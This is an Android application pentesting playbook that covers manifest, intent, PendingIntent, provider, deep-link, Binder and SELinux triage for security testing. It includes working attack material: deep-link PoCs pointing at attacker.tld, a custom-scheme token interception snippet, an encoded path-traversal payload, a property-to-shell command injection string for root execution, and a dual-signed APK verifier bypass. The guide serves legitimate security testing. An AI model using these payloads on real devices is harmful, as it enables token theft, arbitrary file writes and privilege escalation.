# Android Application Pentesting Field Playbook

## 0. Preconditions & Tooling

**When to use:** Before touching any target, confirm the toolchain and device posture below. Many Android techniques are version-gated; a technique that fails silently on the wrong API level is worthless.

| Requirement | Detail |
|---|---|
| Device access | Rooted device or emulator; `adb` over USB or wireless (`adb tcpip 5555`) |
| Static analysis | `apktool`, `jadx`, `apkanalyzer` (Android SDK cmdline-tools), `aapt2`, `apksigner`, `baksmali`/`smali` |
| Dynamic analysis | `adb`, `frida` + `frida-tools`, `mitmproxy`/Burp with the device CA in `user`/`system` store |
| Binder tooling | `service`, `dumpsys`, `binderfs` (`/dev/binderfs`), `binder-scanner.py`, `sesearch`/`seinfo` (AOSP `sepolicy-analyze`) |
| Target SDK awareness | `apkanalyzer manifest print <apk>` → `targetSdkVersion`; device `ro.build.version.sdk` (API level) |

Install helper:

```
adb shell pm list packages -3
adb shell settings put global adb_enabled 1
adb shell getprop ro.build.version.sdk
```

## 1. Android Security Model Triage

**When to use:** First pass on any app. Establish trust boundaries before attacking components.

| Concept | Testable property | Operator check |
|---|---|---|
| UID separation | Each app runs under its own UID; data dirs private | `adb shell dumpsys package <pkg> | grep userId` |
| `android:sharedUserId` | Two apps share UID → shared compromise | grep manifest for `sharedUserId` |
| Sandbox + SELinux | Per-process VM; SELinux enforcing from Android 5.0 | `adb shell getenforce` |
| Permissions | `normal` (auto-grant), `dangerous` (runtime prompt), `signature` (same cert), `signatureOrSystem` | Enumerate `uses-permission` vs requested runtime grants |

Dangerous-permission audit:

```
adb shell dumpsys package com.target | grep -A40 "runtime permissions"
```

**Preconditions:** `dumpsys package` requires shell/`adb` privileges only (no root). Reading `/data/data/<pkg>` requires root.

## 2. Rooting and Custom ROMs

**When to use:** Need app-private data, native library access, or to test pre-installed/privileged apps.

1. Root generally requires 1–2 device/version-specific exploits; the `su` binary is usually dropped into a `PATH` dir such as `/system/xbin`.
2. Root manager apps (Superuser, SuperSU) front the `su` binary and mediate prompts.
3. Custom firmware (OmniROM, LineageOS) replaces the OS; bootloader unlock is sometimes possible without rooting when the OEM documents it.
4. **Risk:** rooting lets any app request root; treat a rooted device as a hostile environment for auth-flow testing.

```
adb shell su -c id
adb shell su -c ls -la /data/data/com.target/
```

## 3. APK Structure & Static Triage

**When to use:** Before dynamic testing. Always unpack and read the manifest first.

| Entry | Contents |
|---|---|
| `AndroidManifest.xml` | Components, permissions, exported flags, intent filters |
| `META-INF/` | Signing certificate (v1 JAR signature) |
| `classes.dex` | Dalvik bytecode (ART on Android 5.0+) |
| `lib/<abi>/` | Native libs: `armeabi`, `armeabi-v7a`, `x86`, `mips` |
| `assets/` | Misc files, sometimes extra DEX or hidden native libs (malware concealment) |
| `res/` | Uncompiled resources; `res/xml/file_paths.xml` for FileProvider |
| `resources.arsc` | Precompiled resources / binary XML |

Unpack and enumerate:

```
unzip -o target.apk -d target_apk
apktool d target.apk -o target_apktool -f
jadx -d target_jadx target.apk
aapt2 dump badging target.apk
apkanalyzer manifest print target.apk | grep -nE 'targetSdkVersion|intentMatchingFlags|exported'
```

Pre-installed system apps (often over-permissioned, sometimes running as root) live in `/system/app` and `/system/priv-app`; some are AOSP, some OEM, some carrier-added. AOSP-optimized apps may ship without `classes.dex`.

## 4. Manifest Triage (Android 11+)

**When to use:** Modern APK (targetSdk 31+). The manifest alone yields attack surface and platform assumptions.

1. `android:exported` — from Android 12 / targetSdk 31 onward, components with intent-filters must declare it. Enumerate all exported Activities, Services, Receivers, Providers.
2. Backup / device transfer — check `android:allowBackup` **and** `android:fullBackupContent` (legacy) **and** `android:dataExtractionRules` (Android 12+). Broad rules leak secrets via cloud backup or device migration.
3. Package visibility — the `<queries>` block (Android 11+) names the external apps the target expects to talk to (banking, authenticator, wallet, browser, MDM). Missing `<queries>` breaks implicit-intent PoCs that need a matching handler installed.
4. Treat backup rules and `<queries>` as recon gold: they expose restore/import paths, third-party trust relationships, and app-to-app flows to hijack.

```
apkanalyzer manifest print target.apk | grep -nE 'allowBackup|fullBackupContent|dataExtractionRules|<queries|sharedUserId'
```

## 5. Intent Model Review

**When to use:** Core inter-component attack surface. Intents are messages carrying data; a mis-scoped intent is a sink.

| Intent type | Reachability | Operator note |
|---|---|---|
| Explicit | Named component (`setClassName`) | Bypasses intent-filter matching; always try exported private-looking components |
| Implicit | Resolved via filters | Action + data + category must all match; `priority` −1000..1000 drives resolution order |
| Broadcast | Multi-receiver | Ordered broadcasts can be modified/dropped by high-priority receivers |
| PendingIntent | Token acting as the victim app | Mutable + implicit = redirection primitive |

1. Component is public if `exported="true"` **or** it declares an intent-filter (unless explicitly `exported="false"`).
2. Add `android:permission` to constrain cross-app access.
3. Intent resolution picks the highest `priority` filter; ties raise a chooser dialog.

Explicit intent construction (attacker side):

```
Intent intent = new Intent();
intent.setClassName("com.other.app", "com.other.app.ServiceName");
context.startService(intent);
```

Implicit intent construction:

```
Intent email = new Intent(Intent.ACTION_SEND, Uri.parse("mailto:"));
```

## 6. PendingIntent Triage

**When to use:** Notification, widget, and exported-receiver flows.

1. Apps targeting **Android 12+** must declare `FLAG_IMMUTABLE` or `FLAG_MUTABLE` explicitly — grep for `PendingIntent.getActivity`, `getBroadcast`, `getService` and confirm the flag and whether the wrapped Intent is explicit.
2. Mutable PendingIntent + unset base Intent fields → `fillIn()` lets another app inject extras, data, action, package, or component. Result: intent redirection / privilege confusion.
3. One-shot flows (approval, auth callback, single-use action) missing `FLAG_ONE_SHOT` → replay.
4. **Precondition:** on **Android 14+** targets, a mutable PendingIntent wrapping an implicit Intent throws unless the app opts into `FLAG_ALLOW_UNSAFE_IMPLICIT_INTENT`. That opt-in is an immediate finding; older apps remain exploitable.

Minimal vulnerable pattern:

```
Intent i = new Intent(); // implicit + fields still empty
PendingIntent pi = PendingIntent.getActivity(
context,
0,
i,
PendingIntent.FLAG_MUTABLE
);
```

## 7. Broadcast Receiver Review

**When to use:** Any app declaring receivers, or using `registerReceiver` at runtime.

1. Static receivers: filtered by `uses-permission` and intent-filter in the manifest. Dynamic receivers: `registerReceiver` / `ContextCompat.registerReceiver` with an optional permission.
2. `onReceive` receives the Intent and must validate all data — critical in **ordered** broadcasts, where a receiver can mutate or drop the Intent.
3. **Android 14+ target requirement:** dynamically registered receivers must pick `RECEIVER_EXPORTED` or `RECEIVER_NOT_EXPORTED`. `RECEIVER_EXPORTED` is invisible to manifest grepping — treat it as forgotten attack surface.
4. If a receiver uses `RECEIVER_EXPORTED` for framework/vendor broadcasts (Bluetooth, telephony, OEM actions), immediately test whether an unprivileged app can send the same action with attacker-controlled extras.

```
adb shell am broadcast -a com.vendor.action.X --es key "value"
adb shell dumpsys package com.target | grep -i receiver
```

### Weak challenge-response receivers

**When to use:** OEM receiver exports a `VERIFY_*` / `AUTH_*` value and gates access on it.

1. Look for a global/static `Random` seeded once per process (`new Random(System.currentTimeMillis())`).
2. Look for 30–60 second validity windows.
3. Look for other exported components that crash on `intent.getData()`, missing extras, or bad casts — that is your restart primitive, which resets the RNG seed to a predictable launch time.
4. Brute-force the seed window offline, then replay the challenge answer.

## 8. Content Provider Review

**When to use:** Exported provider found in manifest, or app shares data/files with other apps.

1. If a provider is exported, declare **both** `readPermission` and `writePermission`. Omitted `writePermission` defaults to null → any app may attempt `insert`/`update`/`delete` if implemented.
2. Never concatenate untrusted `projection`, `selection`, `selectionArgs`, or `sortOrder` into raw SQL. Use a projection map (`SQLiteQueryBuilder`) and fixed WHERE templates.
3. Prefer `exported="false"`. For selective sharing use `grantUriPermissions` with `path` / `pathPrefix` / `pathPattern`.
4. `FileProvider` (specialized provider) shares files via `android:resource` → `res/xml/file_paths.xml`; an over-broad path exposes sensitive files.

```
adb shell content query --uri content://com.target.provider/table
adb shell content insert --uri content://com.target.provider/table --bind _id:i:1
adb shell dumpsys package com.target | grep -i provider
```

## 9. DocumentProvider Restore / Import Path Traversal

**When to use:** An exported receiver or service accepts DocumentProvider / tree URIs and copies them to local storage.

The bug is usually in the **consumer**, not the provider. Classic anti-pattern derives the destination from `DocumentsContract.getDocumentId(srcUri)` via string ops and hands it to `new File(...)`:

```
File dstFile = new File(
DocumentsContract.getDocumentId(srcUri)
.replaceFirst(rootDocumentId, tempFolderPath) // no canonicalization
);
try (InputStream in = resolver.openInputStream(srcUri);
OutputStream out = new FileOutputStream(dstFile)) {
// copy attacker-controlled bytes
}
```

1. Grep for `DocumentsContract.getDocumentId`, `Uri.getPath`, `mkdirs`, `openInputStream`, `FileOutputStream`.
2. Enumerate restore/import/migration entry points accepting URI arrays (`SAVE_URI_PATHS`, `EXTRA_STREAM`, `ClipData`).
3. Craft an encoded traversal (`data%2F..%2Fpayload.apk`) that decodes after the provider's own decoding → escapes the intended directory → arbitrary write inside the victim sandbox (cached plugins, downloaded APKs, restore targets).
4. Verify: the final path is never checked with `getCanonicalPath()` + `startsWith()`.

```
adb shell am broadcast -a com.target.RESTORE --esa SAVE_URI_PATHS "content://com.attacker.docs/document/data%2F..%2Fpayload.apk"
```

## 10. WebView Review

**When to use:** App embeds WebView; deep link hands attacker input to `loadUrl`.

1. `WebViewClient` handles basic HTML but does **not** support the JavaScript alert dialog — use it to distinguish XSS behavior; `WebChromeClient` gives full Chrome-like behavior.
2. Loading APIs: `loadUrl`, `loadData`, `loadDataWithBaseURL`. All are sinks for untrusted URLs/files.
3. `setJavaScriptEnabled(false)` blocks XSS. `setAllowContentAccess(true)` lets the WebView reach Content Providers — restrict unless URLs are verified.
4. `setAllowFileAccess(false)` restricts filesystem access (some asset exceptions remain).
5. JS bridge: methods reachable from JS must be annotated `@JavascriptInterface` (required since Android 4.2).

```
adb shell am start -a android.intent.action.VIEW -d "myapp://host/web?url=javascript:alert(1)"
```

## 11. Deep Links and App Links

**When to use:** App registers custom schemes or `http/https` filters. Entry points are the exported + BROWSABLE activities.

1. Deep link = URL → Intent. Scheme declared on the Activity's `<data>`; category `BROWSABLE` makes it reachable from a browser. Host/path go in the `<data>` element.
2. Find the handler code: locate the deep-linked Activity and read `onNewIntent`.
3. Validation-bypass heuristics on the host check: `endsWith()`, `contains()`, permissive regex, substring allowlists. Try attacker-controlled subdomains, prefix/suffix tricks, and UTF-8/double encoding.
4. WebView sink: if the handler forwards the URI or query params to `WebView.loadUrl(...)`, coerce the app to render attacker content; if scheme validation is lax, also try `javascript:` and external `https://`.
5. Prioritise paths containing `login`, `reset`, `payment`, `wallet`, `admin`.

adb PoC templates:

```
# Generic implicit VIEW (custom scheme or App Link)
adb shell am start -a android.intent.action.VIEW \
-d "myscheme://com.example.app/web?url=https://attacker.tld/payload.html"

# Explicitly target a specific Activity
adb shell am start -a com.example/.MainActivity -a android.intent.action.VIEW \
-d "myapp://host/path?redirect=https://attacker.tld"

# Try javascript: when scheme filters are lax
adb shell am start -a android.intent.action.VIEW \
-d "myapp://host/web?url=javascript:alert(1)"
```

Operational tip: capture several payload variants (external URL vs `javascript:`) and replay against device/emulator quickly to separate real issues (open redirect, auth bypass, WebView URL injection) from static-analysis noise.

### Verified App Links (`android:autoVerify`)

**When to use:** App declares `autoVerify="true"` on VIEW + BROWSABLE `http/https` filters.

Verification checks the target host's `/.well-known/assetlinks.json`. Mis-verification drops the flow back to a chooser/browser path, reviving hijack and phishing.

```
# Force a fresh verification attempt
adb shell pm verify-app-links --re-verify com.target.app

# Inspect current per-domain status
adb shell pm get-app-links com.target.app
```

Check: SHA-256 fingerprint mismatch in `assetlinks.json`; host canonicalization mistakes (`www` vs apex, trailing dot, redirects, dead subdomains). **Precondition:** on Android 11 and lower, one bad host in an App Link declaration can fail verification for all hosts in that declaration.

## 12. Custom-Scheme Handler Hijacking

**When to use:** App ships a login/onboarding flow carrying a secret in the URI, e.g. `myapp://bind?code=<token>`. Custom schemes do not prove ownership — any installed app can register the same scheme and receive the deep link.

Attacker manifest (register the victim's scheme on an exported Activity):

```
<intent-filter>
<action android:name="android.intent.action.VIEW" />
<category android:name="android.intent.category.DEFAULT" />
<category android:name="android.intent.category.BROWSABLE" />
<data android:scheme="myapp" />
</intent-filter>
```

Minimal interception logic:

```
Intent intent = getIntent();
Uri data = intent.getData();
String code = data != null ? data.getQueryParameter("code") : null;
// Exfiltrate or replay the token
```

Test procedure:

1. Search manifest, Java/Kotlin, and backend responses for auth deep links: `login`, `bind`, `register`, `signin`, `oauth`, `activate`, `reset`, `magic`.
2. Confirm the flow puts reusable secrets in URI query/path rather than in a trusted app-to-backend exchange.
3. Install the scheme-claiming PoC app and replay the victim flow from every reachable entry point: QR scan, HTML link, and adb:

```
adb shell am start -a android.intent.action.VIEW \
-d "myapp://bind?code=test-token"
```

4. Record whether the attacker app receives the full URI, whether a chooser appears, and whether the intercepted token replays remotely to complete login/onboarding.

**Precondition:** the victim flow must be triggerable from an implicit VIEW resolution (QR scan + OS "open link" prompt is the classic path). A flow only reachable from inside the trusted app is not hijackable this way.

Hardening reference: prefer verified https App Links; never place reusable secrets in hijackable deep links — bind to app/backend session and expire after one use.

## 13. Android 16 (API 36) Intent Hardening

**When to use:** Target device is Android 16, or the app targets API 36. Two independent controls change PoC behaviour, so a PoC that works on 35 and fails on 36 may be hitting a platform mitigation rather than an app bug.

1. **Nested-intent launch protection (on by default for all apps on Android 16).** When an app unparcels an embedded Intent received from another app, the platform tracks the creator and blocks the later launch if the provenance token is invalid, the creator could not launch the target, or the creator could not grant the requested URI access. Search Java/Kotlin and Smali for `removeLaunchSecurityProtection()` (including reflective calls) — it deliberately removes this check and restores an intent-redirection surface.
2. **Strict incoming intent matching (opt-in, apps targeting Android 16+).** `android:intentMatchingFlags="enforceIntentFilter"` makes cross-app explicit Intents match the target component's filter and prevents actionless Intents from matching. `none` disables the rules; `allowNullAction` relaxes only the missing-action check. It does not affect communication inside the same app.

Triage commands:

```
apkanalyzer manifest print target.apk | grep -nE 'targetSdkVersion|intentMatchingFlags|exported'

# Mutate action/data against a known exported Activity filter
adb shell am start -W -n com.target/.EntryActivity -a com.attacker.UNEXPECTED -d 'https://wrong.example/'
adb shell am start -W -n com.target/.EntryActivity # null action

adb logcat -s PackageManager
```

**Precondition:** always repeat nested-intent PoCs on both API 35 and API 36. Under strict matching, blocked cross-app calls log under `PackageManager` with messages containing `Intent does not match component's intent filter` or `Access blocked`.

## 14. AIDL / Binder Service Enumeration

**When to use:** The AIDL layer performs no access control; any exported Binder service is attack surface. Requires `adb shell` (shell UID is enough for `service call`; some transactions need root).

**Precondition:** service must be registered in the binder table at test time; transaction codes and layouts are build-specific.

### 1. Discover running services

```
# from an adb shell (USB or wireless)
service list # simple one-liner
am list services # identical output, ActivityManager wrapper
```

Output shape:

```
145 mtkconnmetrics: [com.mediatek.net.connectivity.IMtkIpConnectivityMetrics]
146 wifi : [android.net.wifi.IWifiManager]
```

- The index (first column) is assigned at runtime — do not rely on it across reboots.
- The Binder name (e.g. `mtkconnmetrics`) is what `service call` takes.
- The bracketed value is the fully-qualified AIDL interface the stub was generated from.

### 2. Obtain the interface descriptor (PING)

Every Binder stub implements transaction code `0x5f4e5446` (1598968902 decimal, ASCII `_NTF`).

```
service call mtkconnmetrics 1 # 1 == decimal 1598968902 mod 2^32
```

A valid reply returns the interface name encoded as a UTF-16 string inside the Parcel.

### 3. Call a transaction

Syntax: `service call <name> <code> [type value ...]`

| Specifier | Meaning |
|---|---|
| `i32` | signed 32-bit |
| `i64` | signed 64-bit |
| `s16` | UTF-16 string (Android 13+ uses `utf16`) |

```
service call mtkconnmetrics 8 i32 1
```

### 4. Brute-force unknown methods

Iterate codes until the reply changes from `Result: Parcel(00000000 00000000)` ("Not a data message") to a normal Parcel or a `SecurityException`.

```
for i in $(seq 1 50); do
printf "[+] %2d -> " $i
service call mtkconnmetrics $i 2>/dev/null | head -1
done
```

If the service was compiled with ProGuard, method mapping must be guessed — continue to step 5.

### 5. Map codes to methods via `onTransact()`

Decompile the jar/odex implementing the interface (AOSP stubs: `/system/framework`; OEM: `/system_ext`, `/vendor`). `Stub.onTransact()` holds the `switch(transactionCode)`:

```
case TRANSACTION_updateCtaAppStatus: // 5
data.enforceInterface(DESCRIPTOR);
int appId = data.readInt();
boolean ok = data.readInt() != 0;
updateCtaAppStatus(appId, ok);
reply.writeNoException();
return true;
```

### 6. Spot missing permission checks

Authorisation lives in the implementation (often an inner `Impl` class), not in the AIDL layer:

```
private void updateCtaAppStatus(int uid, boolean status) {
if (!isPermissionAllowed()) {
throw new SecurityException("uid " + uid + " rejected");
}
/* privileged code */
}
```

Absence of such a check, or a whitelist keyed only on `uid == 1000` (system), is a vulnerability indicator. Case in point: MediaTek `startMonitorProcessWithUid()` (transaction 8) executed a Netlink message with no permission gate, letting an unprivileged app drive the kernel Netfilter module.

### 7. Automate the assessment

- `binderfs` — exposes `/dev/binderfs` with per-service nodes
- `binder-scanner.py` — walks the binder table and prints ACLs
- Frida shortcut: `Java.perform(()=>console.log(android.os.ServiceManager.listServices().toArray()))`

### 8. Calling a vendor AIDL service from Java

**Precondition:** the caller's SELinux domain must be allowed to look up and call the service; `ServiceManager` is a non-SDK API, so the caller needs framework stubs at build time and a runtime context permitted to use it — reflection alone does not bypass non-SDK restrictions. Applies to AIDL only; HIDL uses the separate `IHwBinder`/`HwServiceManager` path.

```
IBinder b = ServiceManager.getService("vendor.example.hardware.log.ILog/default");
Parcel data = Parcel.obtain(), reply = Parcel.obtain();
data.writeInterfaceToken("vendor.example.hardware.log.ILog");
data.writeString(command);
b.transact(TRANSACTION_doShell, data, reply, 0);
reply.readException();
```

Older native interfaces use `readString8()`: a 32-bit byte length, then UTF-8 data, a NUL byte, and four-byte alignment. When the Java API has no `writeString8()`, synthesize the padded byte area with `writeByteArray()` and append it past the array-length field:

```
byte[] raw = value.getBytes(StandardCharsets.UTF_8);
data.writeInt(raw.length);
byte[] nul = Arrays.copyOf(raw, raw.length + 1);
Parcel tmp = Parcel.obtain();
tmp.writeByteArray(nul);
data.appendFrom(tmp, 4, tmp.dataSize() - 4);
tmp.recycle();
```

Recover transaction numbers and layouts from the native `Bn*::onTransact` switch and reproduce the exact order of `enforceInterface()`, `readString8()`/`readString16()`, primitive reads, Binder objects, and flags.

## 15. Chaining Vendor Binder Services Across SELinux Domains

**When to use:** A privileged transaction was found; you need to determine whether an unprivileged app can actually reach root through a chain.

Map the full path: `input → Binder service → property or file → init service → command sink → second Binder service`. Each hop can change Linux identity, SELinux domain, readable files, and reachable services.

```
sesearch -A -s dumpstate -c binder sepolicy_clean.bin | grep target_hal
sesearch -T -s hal_target_default -c process sepolicy_clean.bin
seinfo -a target_hal_client -x sepolicy_clean.bin
adb shell 'cat /proc/ /status | grep -E "^(Uid|Cap(Inh|Prm|Eff|Bnd|Amb))"'
adb shell 'cat /proc/ /attr/current'
```

Audit targets:

- Native `onTransact()` cases with no caller UID, permission, or peer-domain check.
- Event handlers copying Binder strings into `property_set()`, especially `ctl.start`, `ctl.restart`, or arguments consumed by an init-managed debug service.
- Root utilities building shell commands from a property, path component, archive member, or log parameter.
- HAL methods named `doShell`, `exec`, `runCommand`, `dump` whose only gate is `getCallingUid() == 0`.
- SELinux attributes admitting several UID-0 domains to the same HAL — a UID check does not distinguish those callers.

**Precondition:** UID 0 alone does not prove the chain works. Extract the compiled policy, verify the intermediate domain can find and call the target service, expand client/server attributes rather than reading literal domain names, inspect `type_transition` rules for the HAL's executable, and decode its capability sets. A full capability bounding set still does not bypass SELinux. Typical flaw: a HAL gates only on `getCallingUid() == 0` while policy permits multiple root processes to call it.

### Property-to-shell injection with a short staging command

**When to use:** A root utility appends an attacker-controlled property to a path and passes each path prefix to `system()`.

Preserve a valid first path component, terminate the intended command with `;`, and comment out the generated suffix with `#`. Keep under Android's property-size limit by placing the real script in storage readable by the target domain and using compact stdin redirection:

```
x;sh /files/boot.sh 2>&1|log -t BinderStage;#
```

The leading `x` lets the directory-building loop reach the vulnerable command; redirected `sh` input avoids spending bytes on an argument; the `log` pipe returns output when the new SELinux domain cannot call back into the app. Confirm the exact property limit and every quoting/path transformation on the target build before crafting the payload.

### Recovering native dispatcher names

If a native event dispatcher exposes no readable event-name strings, inspect `memcmp()` operands — compilers often materialize short literals as little-endian immediate qwords. Decode each constant and concatenate the fragments to recover names traceable to sensitive handlers:

```
import struct
def qw(x):
    return struct.pack("<Q", x)
```

### Staging Java code where the elevated domain can read it

**Precondition:** the installed APK may carry an `apk_data_file` label the new domain cannot read even at UID 0 — test labels and access from the actual domain instead of assuming root overrides SELinux. Workaround: extract `classes.dex` plus a launcher script into the app-specific external-files directory when that path exposes a readable `media_rw_data_file`/FUSE label.

```
export CLASSPATH=/sdcard/Android/data/<pkg>/files/classes.dex
exec /system/bin/app_process /system/bin com.example.Stage argument1
```

Use the Java stage for operations awkward in shell (constructing Binder parcels, passing Binder objects). Record `ls -lZ` output for the APK, staged DEX, script, and process domains so the PoC does not silently depend on a device-specific label.

## 16. Signing, Verifiers, and Artifact Substitution

**When to use:** Target is an OEM store, updater, or helper that installs APKs.

### Deterministic installer cache / artifact substitution

1. Find where the store/updater downloads an installable artifact and how it decides "already downloaded".
2. Dangerous pattern: cache hit decided by existence + size only (e.g. `file.length() >= expectedSize`) before a later install stage.
3. If you can write attacker bytes to that exact path, the next deep link / broadcast / API trigger reuses the substituted artifact.
4. Most damaging when the app auto-installs helper APKs, plugins, or "shell" launchers without user confirmation.

### Custom APK verifier confusion / mixed-scheme abuse

Audit whether the store's own verification matches platform rules. Red flags:

- A present v3 signing block fails signer validation but the custom verifier silently falls back to v2 instead of rejecting.
- v2 verification checks only the signature over the embedded digest, without recomputing the digest from the APK contents.
- Package-name or metadata checks exist, but signer validation is not bound to the actual file body.

This enables a dual-signed APK: build the payload with the expected package name, sign it with an attacker-controlled v3 signature only, then transplant a trusted APK's v2 signing block into the payload. The custom verifier accepts the trusted v2 block; Android installs the same APK using the valid attacker v3 block.

```
apksigner sign \
--ks key.jks \
--out payload-v3.apk \
--v1-signing-enabled false \
--v2-signing-enabled false \
--v3-signing-enabled true \
payload.apk

apksigner verify --verbose --print-certs payload-v3.apk
```

## 17. Management and Platform Features

**When to use:** Device-management posture, install-time controls, and pre-install validation.

- **App signing:** every APK must be signed; the device package manager verifies the certificate at install. Self-signed or CA-certified both exist.
- **Verify Apps (Android 4.2+):** apps can be checked for safety before install; warn or block. Test whether the target build enforces this (Play Protect / OEM verifier policies).
- **MDM / Device Administration API:** an admin app enforces password policy, storage encryption, and remote wipe. Check `dpm` state and admin receiver exposure:

```
adb shell dumpsys device_policy
adb shell dpm list-owners
```

```
// Example of enforcing a password policy with MDM
DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
ComponentName adminComponent = new ComponentName(context, AdminReceiver.class);

if (dpm.isAdminActive(adminComponent)) {
// Set minimum password length
dpm.setPasswordMinimumLength(adminComponent, 8);
}
```

## 18. Triage Checklist

| Step | Question | Evidence to capture |
|---|---|---|
| Manifest | Which components are exported, and how are they gated? | merged manifest dump, `exported`/`permission` pairs |
| Intents | Any implicit intent built from attacker data? | smali/Java snippets, `PendingIntent` flags |
| Receivers | Any `RECEIVER_EXPORTED` or unordered-broadcast trust? | `registerReceiver` call sites |
| Providers | Are `readPermission`/`writePermission` set and SQL parameterised? | provider manifest block, query() code |
| Backup | Are `fullBackupContent`/`dataExtractionRules` narrow? | XML rule files |
| Deep links | Is the host validated weakly; do secrets ride in the URI? | `onNewIntent` code, scheme registrations |
| WebView | Does attacker input reach `loadUrl`/`loadData`? | sink call sites |
| Binder | Which services lack a UID/permission gate? | `service list`, `onTransact` switches |
| Signing | Does a custom verifier trust a weaker scheme? | installer verification code |
| SELinux | Can the reached domain actually call the next hop? | `sesearch`/`seinfo` output |

```
adb logcat -c
adb shell am start -W -n com.target/.ExportedActivity -a android.intent.action.VIEW -d "scheme://host/path?x=1"
adb logcat -d | grep -iE 'PackageManager|ActivityManager|SecurityException|Access blocked'
```
